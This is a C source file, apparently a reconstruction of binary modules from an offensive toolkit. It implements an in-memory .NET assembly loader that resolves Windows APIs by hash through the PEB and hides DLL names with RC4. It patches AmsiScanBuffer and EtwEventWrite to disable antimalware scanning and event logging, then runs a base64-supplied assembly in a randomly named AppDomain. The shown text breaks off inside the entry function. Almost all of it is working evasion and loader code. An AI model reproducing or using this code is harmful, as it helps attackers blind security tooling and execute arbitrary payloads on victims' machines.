/*
 * sharpreflect.c - source-level reconstruction of xmodlib modules
 *   20_sharpreflect_x86.bin / 21_sharpreflect_x64.bin
 *
 * The original is a no-import, self-contained x86/x64 DLL whose entrypoint
 * receives a pointer to an argv-style array.  argv[0] is a single command
 * string "<base64 .NET assembly> <arguments...>".  The module:
 *   - resolves ntdll/kernel32/msvcrt/oleaut32/crypt32/shell32/amsi/mscoree
 *     exports by custom 32-bit name hashes through the PEB loader list,
 *   - removes spaces from the path prefix and base64-decodes the .NET
 *     assembly which precedes the first space,
 *   - converts the remaining text to UTF-16 and parses it with
 *     CommandLineToArgvW,
 *   - patches AmsiScanBuffer and EtwEventWrite through NtProtectVirtualMemory,
 *   - starts CLR v2 or v4 through ICorRuntimeHost, creates a randomly named
 *     AppDomain, loads the assembly with _AppDomain::Load(byte[]) and invokes
 *     the entry point via _Assembly::get_EntryPoint / _MethodInfo::Invoke.
 *
 * Reconstructed from the exact function boundaries and instruction streams
 * in modules/20_sharpreflect_x86.bin and 21_sharpreflect_x64.bin.
 * The code is intentionally CRT-independent so that it compiles to a PE with
 * no import table, like the original.
 */
#include <stdint.h>
#include <stddef.h>

#ifdef _WIN64
#define WAPI
#define STDMETHODCALLTYPE
#define CDECL
#else
#define WAPI __stdcall
#define STDMETHODCALLTYPE __stdcall
#define CDECL __cdecl
#endif

typedef int32_t HRESULT;
typedef uint32_t DWORD;
typedef uint16_t WORD;
typedef uint16_t USHORT;
typedef uint32_t ULONG;
typedef int32_t BOOL;
typedef uintptr_t UINT_PTR;
typedef intptr_t LONG_PTR;
typedef void *HMODULE;
typedef void *HANDLE;
typedef const char *LPCSTR;
typedef char *LPSTR;
typedef const wchar_t *LPCWSTR;
typedef wchar_t *LPWSTR;
typedef void *PVOID;
typedef void *LPVOID;
typedef wchar_t *BSTR;
typedef uint8_t BYTE;

#define TRUE 1
#define FALSE 0
#define S_OK ((HRESULT)0)
#define E_FAIL ((HRESULT)0x80004005)
#define E_INVALIDARG ((HRESULT)0x80070057)
#define E_OUTOFMEMORY ((HRESULT)0x8007000E)
#define E_NOINTERFACE ((HRESULT)0x80004002)

/* Minimal Windows ABI types used by the recovered module. */
typedef struct { uint32_t Data1; uint16_t Data2; uint16_t Data3; uint8_t Data4[8]; } GUID;
typedef const GUID *REFGUID;
typedef const GUID *REFCLSID;
typedef const GUID *REFIID;

typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    LPWSTR Buffer;
} UNICODE_STRING, *PUNICODE_STRING;
typedef struct _ANSI_STRING {
    USHORT Length;
    USHORT MaximumLength;
    LPSTR Buffer;
} ANSI_STRING, *PANSI_STRING;

typedef struct { DWORD cElements; LONG_PTR lLbound; } SAFEARRAYBOUND;
typedef struct { USHORT vt; USHORT r1; USHORT r2; USHORT r3;
#ifdef _WIN64
    uint64_t data[2];
#else
    uint64_t data[1];
#endif
} VARIANT;

/* Known Windows CLR GUIDs (bytes match .data 0x10003000..0x1000305f). */
static const GUID CLSID_CLRMetaHost =
    {0x9280188D, 0x0E8E, 0x4867, {0xB3,0x0C,0x7F,0xA8,0x38,0x84,0xE8,0xDE}};
static const GUID IID_ICLRMetaHost =
    {0xD332DB9E, 0xB9B3, 0x4125, {0x82,0x07,0xA1,0x48,0x84,0xF5,0x32,0x16}};
static const GUID IID_ICLRRuntimeInfo =
    {0xBD39D1D2, 0xBA2F, 0x486A, {0x89,0xB0,0xB4,0xB0,0xCB,0x46,0x68,0x91}};
static const GUID CLSID_CorRuntimeHost =
    {0xCB2F6722, 0xAB3A, 0x11D2, {0x9C,0x40,0x00,0xC0,0x4F,0xA3,0x0A,0x3E}};
static const GUID IID_ICorRuntimeHost =
    {0xCB2F6723, 0xAB3A, 0x11D2, {0x9C,0x40,0x00,0xC0,0x4F,0xA3,0x0A,0x3E}};
static const GUID IID__AppDomain =
    {0x05F696DC, 0x2B29, 0x3663, {0xAD,0x8B,0xC4,0x38,0x9C,0xF2,0xA7,0x13}};

/* Function pointer types: Windows APIs are stdcall on x86, CRT is cdecl. */
typedef HMODULE (WAPI *LoadLibraryA_t)(LPCSTR);
typedef DWORD (WAPI *GetFileAttributesW_t)(LPCWSTR);
typedef DWORD (WAPI *GetFileAttributesA_t)(LPCSTR);
typedef void (WAPI *ExitProcess_t)(DWORD);
typedef BOOL (WAPI *WaitForSingleObject_t)(HANDLE, DWORD);
typedef void * (WAPI *LdrGetDllHandleEx_t)(ULONG, PVOID, PUNICODE_STRING, PVOID, HMODULE*);
typedef HRESULT (WAPI *LdrGetProcedureAddress_t)(HMODULE, PANSI_STRING, WORD, PVOID*);
typedef LONG_PTR (WAPI *NtProtectVirtualMemory_t)(HANDLE, PVOID*, size_t*, ULONG, ULONG*);
typedef void * (WAPI *SysAllocString_t)(LPCWSTR);
typedef HRESULT (WAPI *SafeArrayDestroy_t)(void*);
typedef HRESULT (WAPI *SafeArrayPutElement_t)(void*, LONG_PTR*, void*);
typedef void * (WAPI *SafeArrayCreate_t)(USHORT, ULONG, SAFEARRAYBOUND*);
typedef HRESULT (WAPI *SafeArrayLock_t)(void*);
typedef HRESULT (WAPI *SafeArrayUnlock_t)(void*);
typedef HRESULT (WAPI *CryptStringToBinaryA_t)(LPCSTR, DWORD, DWORD, BYTE*, DWORD*, DWORD*, DWORD*);
typedef LPWSTR * (WAPI *CommandLineToArgvW_t)(LPCWSTR, int*);
typedef HRESULT (WAPI *AmsiScanBuffer_t)(void*, PVOID, ULONG, LPCWSTR, void*, uint32_t*);
typedef HRESULT (WAPI *CLRCreateInstance_t)(REFCLSID, REFIID, LPVOID*);
typedef HRESULT (WAPI *CorBindToRuntime_t)(LPCWSTR, LPCWSTR, REFCLSID, REFIID, LPVOID*);

typedef void * (CDECL *calloc_t)(size_t, size_t);
typedef void (CDECL *free_t)(void*);
typedef int (CDECL *rand_t)(void);
typedef void (CDECL *srand_t)(unsigned int);
typedef int64_t (CDECL *time_fn_t)(int64_t*);
typedef int (CDECL *wprintf_t)(const wchar_t*, ...);
typedef int (CDECL *swprintf_s_t)(wchar_t*, size_t, const wchar_t*, ...);
typedef void * (CDECL *acrt_iob_func_t)(unsigned int);
typedef int (CDECL *fflush_t)(void*);

/* GLOBALS: original module has these stored in .data at 10005000..10005094. */
static HMODULE g_ntdll;
static LdrGetDllHandleEx_t pLdrGetDllHandleEx;
static LdrGetProcedureAddress_t pLdrGetProcedureAddress;
static void *pNtCreateEvent;
static void *pRtlRegisterWait;
static void *pRtlDeregisterWaitEx;
static void *pNtClose;
static NtProtectVirtualMemory_t pNtProtectVirtualMemory;
static void *pEtwEventWrite;

static HMODULE g_kernel32;
static WaitForSingleObject_t pWaitForSingleObject;
static GetFileAttributesW_t pGetFileAttributesW;
static LoadLibraryA_t pLoadLibraryA;
static ExitProcess_t pExitProcess;

static fflush_t pfflush;
static free_t pfree;
static rand_t prand;
static calloc_t pcalloc;
static srand_t psrand;
static time_fn_t ptime;
static wprintf_t pwprintf;
static swprintf_s_t pswprintf_s;
static acrt_iob_func_t pAcrtIobFunc;

static SysAllocString_t pSysAllocString;
static SafeArrayPutElement_t pSafeArrayPutElement;
static SafeArrayDestroy_t pSafeArrayDestroy;
static SafeArrayCreate_t pSafeArrayCreate;
static SafeArrayLock_t pSafeArrayLock;
static SafeArrayUnlock_t pSafeArrayUnlock;

static CryptStringToBinaryA_t pCryptStringToBinaryA;
static CommandLineToArgvW_t pCommandLineToArgvW;
static AmsiScanBuffer_t pAmsiScanBuffer;
static HMODULE g_mscoree;

/* ------------------------------------------------------------------------- */
/* tiny freestanding helpers (original sub_10002200 etc).                    */
/* ------------------------------------------------------------------------- */
static void *my_memcpy(void *dst, const void *src, size_t n) {
    unsigned char *d = (unsigned char *)dst;
    const unsigned char *s = (const unsigned char *)src;
    size_t i;
    if (!d || !s) return 0;
    for (i = 0; i < n; ++i) d[i] = s[i];
    return dst;
}
static void *my_memset(void *dst, int c, size_t n) {
    unsigned char *d = (unsigned char *)dst;
    size_t i;
    if (!d) return 0;
    for (i = 0; i < n; ++i) d[i] = (unsigned char)c;
    return dst;
}
static size_t my_strlen(const char *s) {
    size_t n = 0;
    if (!s) return 0;
    while (s[n]) ++n;
    return n;
}

/* ------------------------------------------------------------------------- */
/* PEB / export resolution                                                   */
/* ------------------------------------------------------------------------- */
#ifdef _WIN64
#define PEB_LDR_OFF              0x18u
#define LDR_INLOAD_OFF           0x10u
#define LDR_DLLBASE_OFF          0x30u
#define LDR_BASEDLLNAME_LEN_OFF  0x58u
#define LDR_BASEDLLNAME_BUF_OFF  0x60u
#define EXPORT_DIR_RVA_OFF       0x88u
#define EXPORT_DIR_SIZE_OFF      0x8cu
#else
#define PEB_LDR_OFF              0x0cu
#define LDR_INLOAD_OFF           0x0cu
#define LDR_DLLBASE_OFF          0x18u
#define LDR_BASEDLLNAME_LEN_OFF  0x2cu
#define LDR_BASEDLLNAME_BUF_OFF  0x30u
#define EXPORT_DIR_RVA_OFF       0x78u
#define EXPORT_DIR_SIZE_OFF      0x7cu
#endif

static void *get_peb(void) {
#ifdef _WIN64
    void *p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return p;
#else
    void *p;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(p));
    return p;
#endif
}

static uint16_t rd16(const void *p) { return *(const uint16_t *)p; }
static uint32_t rd32(const void *p) { return *(const uint32_t *)p; }

static uint32_t hash_name(const char *name) {
    uint32_t i = 0;
    const signed char *p = (const signed char *)name;
    while (*p) {
        int32_t c = *p++;
        i = (1025u * (i + (uint32_t)c)) ^ ((1025u * (i + (uint32_t)c)) >> 6);
    }
    return 32769u * (((9u * i) >> 11) ^ (9u * i));
}

/* Return 1 when both strings are equal ignoring ASCII case (original
 * sub_100016dc). */
static int name_equals(const char *a, const char *b) {
    char la[100], lb[124];
    size_t i, na, nb;
    if (!a || !b) return 0;
    na = my_strlen(a);
    nb = my_strlen(b);
    if (na > 99) na = 99;
    if (nb > 123) nb = 123;
    for (i = 0; i < na; ++i) {
        unsigned char c = (unsigned char)a[i];
        if (c >= 'A' && c <= 'Z') c += 32;
        la[i] = (char)c;
    }
    for (i = 0; i < nb; ++i) {
        unsigned char c = (unsigned char)b[i];
        if (c >= 'A' && c <= 'Z') c += 32;
        lb[i] = (char)c;
    }
    la[na] = 0;
    lb[nb] = 0;
    for (i = 0; i <= na && i <= nb; ++i) {
        if (la[i] != lb[i]) return 0;
        if (la[i] == 0) return 1;
    }
    return 0;
}

static void *find_ntdll_base(void) {
    uintptr_t p = (uintptr_t)(*(void **)((uint8_t *)get_peb() + PEB_LDR_OFF));
    for (;;) {
        if (rd16((void *)p) == 0x5A4D) {
            int32_t e = (int32_t)rd32((void *)(p + 0x3c));
            if ((uint32_t)(e - 0x40) <= 0x3bfu &&
                rd32((void *)(p + (uint32_t)e)) == 0x4550u)
                return (void *)p;
        }
        --p;
    }
}

static HMODULE find_loaded_module(const char *name) {
    uint8_t *peb = (uint8_t *)get_peb();
    uint8_t *ldr = *(uint8_t **)(peb + PEB_LDR_OFF);
    uint8_t *entry;
    if (!ldr) return 0;
    entry = *(uint8_t **)(ldr + LDR_INLOAD_OFF);
    while (entry) {
        HMODULE base = *(HMODULE *)(entry + LDR_DLLBASE_OFF);
        uint16_t *buf = *(uint16_t **)(entry + LDR_BASEDLLNAME_BUF_OFF);
        uint16_t len = *(uint16_t *)(entry + LDR_BASEDLLNAME_LEN_OFF);
        char ansi[100];
        unsigned int i, n;
        if (!base || !buf) return 0;
        n = len / 2;
        if (n > 99) n = 99;
        for (i = 0; i < n; ++i) ansi[i] = (char)buf[i];
        ansi[n] = 0;
        if (name_equals(ansi, name)) return base;
        entry = *(uint8_t **)entry;
    }
    return 0;
}

struct ansi_str_recovered { uint16_t Length, MaximumLength; char *Buffer; };
static void *find_export_by_hash(HMODULE mod, uint32_t hash) {
    uint8_t *base = (uint8_t *)mod;
    uint32_t pe, exp_rva, exp_size, n_names;
    uint8_t *exp;
    uint32_t *names, *funcs;
    uint16_t *ords;
    uint32_t i;
    if (!base || rd16(base) != 0x5A4D) return 0;
    pe = rd32(base + 0x3c);
    if (rd32(base + pe) != 0x4550u) return 0;
    exp_rva = rd32(base + pe + EXPORT_DIR_RVA_OFF);
    exp_size = rd32(base + pe + EXPORT_DIR_SIZE_OFF);
    if (!exp_rva) return 0;
    exp = base + exp_rva;
    n_names = rd32(exp + 0x18);
    funcs = (uint32_t *)(base + rd32(exp + 0x1c));
    names = (uint32_t *)(base + rd32(exp + 0x20));
    ords = (uint16_t *)(base + rd32(exp + 0x24));
    for (i = 0; i < n_names; ++i) {
        const char *ename = (const char *)(base + names[i]);
        if (hash_name(ename) == hash) {
            uint32_t ord = ords[i];
            uint32_t rva = funcs[ord];
            if (rva >= exp_rva && rva < exp_rva + exp_size) {
                struct ansi_str_recovered as;
                void *out = 0;
                const char *fwd = (const char *)(base + rva);
                size_t flen = my_strlen(fwd);
                as.Length = (uint16_t)flen;
                as.MaximumLength = (uint16_t)(flen + 1);
                as.Buffer = (char *)fwd;
                if (pLdrGetProcedureAddress) {
                    pLdrGetProcedureAddress(mod,
                        (PANSI_STRING)&as, 0, &out);
                }
                return out;
            }
            return base + rva;
        }
    }
    return 0;
}

static HMODULE load_module(const char *name) {
    (void)find_loaded_module(name);
    return pLoadLibraryA ? pLoadLibraryA(name) : 0;
}

/* ------------------------------------------------------------------------- */
/* RC4 used to hide the DLL names in .rdata                                  */
/* ------------------------------------------------------------------------- */
static void rc4_crypt(const unsigned char *key, int keylen,
                      const unsigned char *in, unsigned char *out, int len) {
    unsigned char s[256];
    int i, j, x, y;
    unsigned char t;
    const char default_key[] = "{-l,\" +r3/#~&;v_";
    if (!key) { key = (const unsigned char *)default_key; keylen = 16; }
    for (i = 0; i < 256; ++i) s[i] = (unsigned char)i;
    for (i = 0, j = 0; i < 256; ++i) {
        j = (j + s[i] + key[i % keylen]) & 255;
        t = s[i]; s[i] = s[j]; s[j] = t;
    }
    x = y = 0;
    for (i = 0; i < len; ++i) {
        x = (x + 1) & 255;
        y = (y + s[x]) & 255;
        t = s[x]; s[x] = s[y]; s[y] = t;
        out[i] = in[i] ^ s[(s[x] + s[y]) & 255];
    }
}

static void decrypt_dll_name(const unsigned char *enc, unsigned int n, char *dst) {
    unsigned char tmp[16];
    unsigned int i;
    rc4_crypt(0, 0, enc, tmp, (int)n);
    for (i = 0; i < n; ++i) dst[i] = (char)tmp[i];
    dst[n] = 0;
}

/* ------------------------------------------------------------------------- */
/* Init: resolve all API pointers exactly as the original module did.        */
/* ------------------------------------------------------------------------- */
static void init_apis(void) {
    unsigned char enc[16];
    HMODULE mod;
    const unsigned char enc_oleaut32[9] = {0x2f,0x78,0x59,0x7a,0xbe,0x28,0x6b,0x1b,0x00};
    const unsigned char enc_crypt32[7]  = {0x23,0x66,0x45,0x6b,0xbf,0x6f,0x6a};
    const unsigned char enc_shell32[7]  = {0x33,0x7c,0x59,0x77,0xa7,0x6f,0x6a};
    const unsigned char enc_amsi[9]     = {0x21,0x79,0x4f,0x72,0xe5,0x38,0x34,0x45,0x00};
    const unsigned char enc_mscoree[7]  = {0x2d,0x67,0x5f,0x74,0xb9,0x39,0x3d};
    (void)enc;

    g_ntdll = (HMODULE)find_ntdll_base();
    pLdrGetDllHandleEx = (LdrGetDllHandleEx_t)find_export_by_hash(g_ntdll, 0xa0fb21b1u);
    pLdrGetProcedureAddress = (LdrGetProcedureAddress_t)find_export_by_hash(g_ntdll, 0x69a5e1fbu);
    pNtCreateEvent = find_export_by_hash(g_ntdll, 0xc057b5c2u);
    pRtlRegisterWait = find_export_by_hash(g_ntdll, 0x2a9b05deu);
    pRtlDeregisterWaitEx = find_export_by_hash(g_ntdll, 0x553938f9u);
    pNtClose = find_export_by_hash(g_ntdll, 0xb1d7c572u);
    pNtProtectVirtualMemory = (NtProtectVirtualMemory_t)find_export_by_hash(g_ntdll, 0x82bb0ee0u);
    pEtwEventWrite = find_export_by_hash(g_ntdll, 0xef9b6f9bu);

    {
        const wchar_t k32name[] = L"kernel32.dll";
        UNICODE_STRING us;
        us.Length = (uint16_t)(2 * (sizeof(k32name) / sizeof(k32name[0]) - 1));
        us.MaximumLength = (uint16_t)(us.Length + 2);
        us.Buffer = (LPWSTR)k32name;
        g_kernel32 = 0;
        if (pLdrGetDllHandleEx)
            pLdrGetDllHandleEx(1, 0, 0, &us, &g_kernel32);
    }
    pWaitForSingleObject = (WaitForSingleObject_t)find_export_by_hash(g_kernel32, 0x000dea0au);
    pGetFileAttributesW = (GetFileAttributesW_t)find_export_by_hash(g_kernel32, 0xb8f32a58u);
    pLoadLibraryA = (LoadLibraryA_t)find_export_by_hash(g_kernel32, 0xec33d795u);
    pExitProcess = (ExitProcess_t)find_export_by_hash(g_kernel32, 0x4a0a610bu);

    mod = load_module("msvcrt.dll");
    pfflush = (fflush_t)find_export_by_hash(mod, 0x93d46e40u);
    pfree = (free_t)find_export_by_hash(mod, 0xe074396au);
    prand = (rand_t)find_export_by_hash(mod, 0x3ed16ff2u);
    pcalloc = (calloc_t)find_export_by_hash(mod, 0xf0e89770u);
    psrand = (srand_t)find_export_by_hash(mod, 0x6fedead0u);
    ptime = (time_fn_t)find_export_by_hash(mod, 0x0f678e23u);
    pwprintf = (wprintf_t)find_export_by_hash(mod, 0xb195a6adu);
    pswprintf_s = (swprintf_s_t)find_export_by_hash(mod, 0xce076167u);
    pAcrtIobFunc = (acrt_iob_func_t)find_export_by_hash(mod, 0x32ffa348u);

    decrypt_dll_name(enc_oleaut32, 8, (char *)enc);
    mod = load_module((const char *)enc);
    pSysAllocString = (SysAllocString_t)find_export_by_hash(mod, 0x7574ec7cu);
    pSafeArrayPutElement = (SafeArrayPutElement_t)find_export_by_hash(mod, 0xa0f25c68u);
    pSafeArrayDestroy = (SafeArrayDestroy_t)find_export_by_hash(mod, 0x69da90e2u);
    pSafeArrayCreate = (SafeArrayCreate_t)find_export_by_hash(mod, 0x7c9a29b7u);
    pSafeArrayLock = (SafeArrayLock_t)find_export_by_hash(mod, 0xd7c80291u);
    pSafeArrayUnlock = (SafeArrayUnlock_t)find_export_by_hash(mod, 0x4cf6a9f4u);

    decrypt_dll_name(enc_crypt32, 7, (char *)enc);
    mod = load_module((const char *)enc);
    pCryptStringToBinaryA = (CryptStringToBinaryA_t)find_export_by_hash(mod, 0x34e9786au);

    decrypt_dll_name(enc_shell32, 7, (char *)enc);
    mod = load_module((const char *)enc);
    pCommandLineToArgvW = (CommandLineToArgvW_t)find_export_by_hash(mod, 0x1072928cu);

    decrypt_dll_name(enc_amsi, 8, (char *)enc);
    mod = load_module((const char *)enc);
    pAmsiScanBuffer = (AmsiScanBuffer_t)find_export_by_hash(mod, 0x725879afu);

    decrypt_dll_name(enc_mscoree, 7, (char *)enc);
    g_mscoree = load_module((const char *)enc);
}

/* ------------------------------------------------------------------------- */
/* Base64 decode through crypt32 (original sub_10001af8).                    */
/* ------------------------------------------------------------------------- */
static uint32_t base64_decode(const char *b64, void **out_ptr) {
    DWORD size = 0;
    void *buf;
    if (!pCryptStringToBinaryA || !b64) return 0;
    pCryptStringToBinaryA(b64, 0, 1, 0, &size, 0, 0);
    buf = pcalloc((size_t)size + 1, 1);
    *out_ptr = buf;
    size = 0;
    if (!pCryptStringToBinaryA(b64, 0, 1, (BYTE *)buf, &size, 0, 0)) {
        pfree(buf);
        *out_ptr = 0;
        return 0;
    }
    return (uint32_t)size;
}

static int path_is_dir(LPCWSTR path) {
    DWORD attr;
    if (!pGetFileAttributesW) return 0;
    attr = pGetFileAttributesW(path);
    if (attr == 0xffffffffu) return 0;
    return (attr & 0x10u) != 0;
}

static int check_v2_dir(void) {
#ifdef _WIN64
    static const wchar_t path[] = L"C:\\Windows\\Microsoft.NET\\Framework64\\v2.0.50727";
#else
    static const wchar_t path[] = L"C:\\Windows\\Microsoft.NET\\Framework\\v2.0.50727";
#endif
    return path_is_dir(path);
}

static int get_v2_runtime(void **out_host) {
    CorBindToRuntime_t fn;
    if (!g_mscoree) return E_FAIL;
    fn = (CorBindToRuntime_t)find_export_by_hash(g_mscoree, 0xdfd5e496u);
    if (!fn || !check_v2_dir()) return E_FAIL;
    return fn(L"v2.0.50727", L"wks", &CLSID_CorRuntimeHost,
              &IID_ICorRuntimeHost, out_host);
}

static int get_v4_runtime(void **out_host, void **out_info, void **out_meta) {
    CLRCreateInstance_t fn;
    HRESULT hr;
    BOOL loadable = 0;
    void **vt;
    if (!g_mscoree) return E_FAIL;
    fn = (CLRCreateInstance_t)find_export_by_hash(g_mscoree, 0x91da117bu);
    if (!fn) return E_FAIL;
    hr = fn(&CLSID_CLRMetaHost, &IID_ICLRMetaHost, out_meta);
    if (hr < 0) return hr;
    vt = *(void ***)(*out_meta);
    hr = ((HRESULT (WAPI *)(void *, LPCWSTR, REFIID, void **))vt[3])
             (*out_meta, L"v4.0.30319", &IID_ICLRRuntimeInfo, out_info);
    if (hr < 0) return hr;
    vt = *(void ***)(*out_info);
    hr = ((HRESULT (WAPI *)(void *, BOOL *))vt[10])(*out_info, &loadable);
    if (hr < 0 || !loadable) return hr < 0 ? hr : E_FAIL;
    hr = ((HRESULT (WAPI *)(void *, REFCLSID, REFIID, void **))vt[9])
             (*out_info, &CLSID_CorRuntimeHost, &IID_ICorRuntimeHost, out_host);
    return hr;
}

/* ------------------------------------------------------------------------- */
/* AMSI / ETW in-memory patch (original sub_10001bdc).                       */
/* ------------------------------------------------------------------------- */
static void patch_amsi_etw(void) {
    if (pAmsiScanBuffer && pNtProtectVirtualMemory) {
        static const unsigned char patch[6] = {0xB8,0x57,0x00,0x07,0x80,0xC3};
        size_t sz = 10;
        ULONG old = 0;
        void *addr = (void *)pAmsiScanBuffer;
        if (pNtProtectVirtualMemory((HANDLE)-1, &addr, &sz, 4, &old) == 0) {
            my_memcpy((void *)pAmsiScanBuffer, patch, 6);
            pNtProtectVirtualMemory((HANDLE)-1, &addr, &sz, (ULONG)old, &old);
        }
    }
    if (pEtwEventWrite && pNtProtectVirtualMemory) {
        static const unsigned char patch[4] = {0xC2,0x14,0x00,0x00};
        size_t sz = 10;
        ULONG old = 0;
        void *addr = (void *)pEtwEventWrite;
        if (pNtProtectVirtualMemory((HANDLE)-1, &addr, &sz, 4, &old) == 0) {
            my_memcpy((void *)pEtwEventWrite, patch, 4);
            pNtProtectVirtualMemory((HANDLE)-1, &addr, &sz, (ULONG)old, &old);
        }
    }
}

static void random_domain_name(char *buf, int n) {
    static const char alphabet[] = "abcdefghijklmnopqrstuvwxyz1234567890";
    int i;
    my_memset(buf, 0, (size_t)n);
    for (i = 0; i < n; ++i) buf[i] = alphabet[prand() % 36];
    buf[n] = 0;
}

static int payload_clr_version(const unsigned char *buf, uint32_t size) {
    static const unsigned char marker[10] = "v4.0.30319";
    uint32_t i, j;
    for (i = 0; i < size; ++i) {
        for (j = 0; j < 10; ++j) {
            if (buf[i + j] != marker[j]) break;
            if (j == 9) return 4;
        }
    }
    return 2;
}

static void *safe_array_data(void *sa) {
    return *(void **)((uint8_t *)sa + (sizeof(void *) == 8 ? 0x10u : 0x0cu));
}

/* ------------------------------------------------------------------------- */
/* Execute the decoded .NET assembly in a new AppDomain (sub_10001d1c).      */
/* ------------------------------------------------------------------------- */
static int execute_dotnet(void *payload, uint32_t payload_size,
                          int argc, wchar_t **argv) {
    SAFEARRAYBOUND b_args, b_params, b_bytes;
    void *sa_args = 0, *sa_params = 0, *sa_bytes = 0;
    void *host = 0, *info = 0, *meta = 0;
    void *appdomain = 0, *appdispatch = 0, *assembly = 0, *method = 0;
    VARIANT var_args, obj, ret;
    HRESULT hr = S_OK;
    int clr_ver;
    int i;
    char rname[16];
    wchar_t wname[12];
    void **vt;

    if (psrand && ptime) psrand((unsigned int)ptime(0));

    b_args.cElements = (DWORD)argc;
    b_args.lLbound = 0;
    if (pSafeArrayCreate) sa_args = pSafeArrayCreate(8, 1, &b_args);
    for (i = 0; i < argc; ++i) {
        BSTR bs;
        LONG_PTR idx = i;
        if (!pSysAllocString || !pSafeArrayPutElement) break;
        bs = pSysAllocString(argv[i]);
        pSafeArrayPutElement(sa_args, &idx, bs);
    }

    b_params.cElements = 1;
    b_params.lLbound = 0;
    if (pSafeArrayCreate) sa_params = pSafeArrayCreate(12, 1, &b_params);
    my_memset(&var_args, 0, sizeof(var_args));
    var_args.vt = 0x2008; /* VT_ARRAY | VT_BSTR */
    *(void **)((uint8_t *)&var_args + 8) = sa_args;
    {
        LONG_PTR idx = 0;
        if (pSafeArrayPutElement) pSafeArrayPutElement(sa_params, &idx, &var_args);
    }

    b_bytes.cElements = (DWORD)payload_size;
    b_bytes.lLbound = 0;
    if (pSafeArrayCreate) sa_bytes = pSafeArrayCreate(17, 1, &b_bytes);
    if (sa_bytes && pSafeArrayLock && pSafeArrayUnlock) {
        pSafeArrayLock(sa_bytes);
        my_memcpy(safe_array_data(sa_bytes), payload, payload_size);
        pSafeArrayUnlock(sa_bytes);
    }

    clr_ver = payload_clr_version((const unsigned char *)payload, payload_size);

    if (g_mscoree) {
        if (clr_ver == 4) {
            if (get_v4_runtime(&host, &info, &meta) < 0) {
                if (pwprintf) pwprintf(L"[-] CLR v4.0.30319 not found\n");
                goto cleanup;
            }
            if (pwprintf)
                pwprintf(L"[+] Running dotnet_v%lu in CLR v4.0.30319\n", 4u);
        } else {
            if (get_v2_runtime(&host) < 0) {
                if (get_v4_runtime(&host, &info, &meta) < 0) {
                    if (pwprintf) pwprintf(L"[-] CLR v2/v3/v4 not found\n");
                    goto cleanup;
                }
                if (pwprintf)
                    pwprintf(L"[+] Running dotnet_v%lu in CLR v4.0.30319\n", (unsigned long)clr_ver);
            } else {
                if (pwprintf)
                    pwprintf(L"[+] Running dotnet_v%lu in CLR v2.0.50727\n", (unsigned long)clr_ver);
            }
        }
    }

    patch_amsi_etw();
    if (pwprintf) pwprintf(L"[+] Patched EtwEventWrite/AMSI\n");

    if (!host) goto cleanup;
    vt = *(void ***)host;
    hr = ((HRESULT (WAPI *)(void *))vt[10])(host); /* ICorRuntimeHost::Start */
    if (hr < 0) goto report_error;

    random_domain_name(rname, 10);
    if (pswprintf_s) pswprintf_s(wname, 11, L"%S", rname);
    else { wname[0] = 0; }

    vt = *(void ***)host;
    hr = ((HRESULT (WAPI *)(void *, LPCWSTR, void *, void **))vt[12])
             (host, wname, 0, &appdomain); /* CreateDomain */
    if (hr < 0) goto report_error;

    vt = *(void ***)appdomain;
    hr = ((HRESULT (WAPI *)(void *, REFIID, void **))vt[0])
             (appdomain, &IID__AppDomain, &appdispatch);
    if (hr < 0) goto report_error;

    vt = *(void ***)appdispatch;
    hr = ((HRESULT (WAPI *)(void *, void *, void **))vt[45])
             (appdispatch, sa_bytes, &assembly); /* _AppDomain::Load(byte[]) */
    if (hr < 0) goto report_error;

    vt = *(void ***)assembly;
    hr = ((HRESULT (WAPI *)(void *, void **))vt[16])
             (assembly, &method); /* _Assembly::get_EntryPoint */
    if (hr < 0) goto report_error;

    my_memset(&obj, 0, sizeof(obj));
    obj.vt = 1; /* VT_NULL */
    my_memset(&ret, 0, sizeof(ret));
    vt = *(void ***)method;
    hr = ((HRESULT (WAPI *)(void *, VARIANT, void *, VARIANT *))vt[37])
             (method, obj, sa_params, &ret); /* _MethodInfo::Invoke */
report_error:
    if (hr != 0 && pwprintf) pwprintf(L"[-] E: 0x%0lx\n", (unsigned long)hr);

cleanup:
    if (sa_args && pSafeArrayDestroy) pSafeArrayDestroy(sa_args);
    if (sa_params && pSafeArrayDestroy) pSafeArrayDestroy(sa_params);
    if (sa_bytes && pSafeArrayDestroy) pSafeArrayDestroy(sa_bytes);
    if (method) { vt = *(void ***)method; ((ULONG (WAPI *)(void *))vt[1])(method); }
    if (assembly) { vt = *(void ***)assembly; ((ULONG (WAPI *)(void *))vt[1])(assembly); }
    if (appdomain) { vt = *(void ***)appdomain; ((ULONG (WAPI *)(void *))vt[1])(appdomain); }
    if (appdispatch) { vt = *(void ***)appdispatch; ((ULONG (WAPI *)(void *))vt[1])(appdispatch); }
    if (host) {
        vt = *(void ***)host;
        ((HRESULT (WAPI *)(void *))vt[11])(host); /* Stop */
        ((ULONG (WAPI *)(void *))vt[1])(host);
    }
    if (info) { vt = *(void ***)info; ((ULONG (WAPI *)(void *))vt[1])(info); }
    if (meta) { vt = *(void ***)meta; ((ULONG (WAPI *)(void *))vt[1])(meta); }
    return 0;
}

/* ------------------------------------------------------------------------- */
/* Module entry point (original 0x10001828).                                 */
/* ------------------------------------------------------------------------- */
void CDECL module_entry(char **argv) {
    char *cmd;
    size_t len, i, j;
    char *buf_a, *buf_b;
    uint32_t decoded_size;
    void *decoded = 0;
    int argc = 0;
    wchar_t **wargv = 0;
    wchar_t *wide_cmd = 0;
    char *wide_scratch = 0;

    init_apis();
    if (!argv) return;
    cmd = argv[0];
    if (!cmd) return;
    len = my_strlen(cmd);
    buf_a = (char *)pcalloc(len + 1, 1);
    buf_b = (char *)pcalloc(len + 1, 1);
    for (i = 0; i < len; ++i) {
        if (cmd[i] == ' ') {
            for (j = i + 1; j < len; ++j)
                buf_b[j - i - 1] = cmd[j];
            buf_b[len - i - 1] = 0;
            i = len;
        }
        if (i < len) buf_a[i] = cmd[i];
    }
    buf_a[len] = 0;
    decoded_size = base64_decode(buf_a, &decoded);
    if (decoded_size != 0) {
        size_t blen = my_strlen(buf_b);
        if (blen > 0) {
            wide_scratch = (char *)pcalloc((blen + 1) * 2, 1);
            if (wide_scratch) {
                if (pswprintf_s)
                    pswprintf_s((wchar_t *)wide_scratch, blen + 1, L"%S", buf_b);
                wide_cmd = (wchar_t *)wide_scratch;
                if (pCommandLineToArgvW)
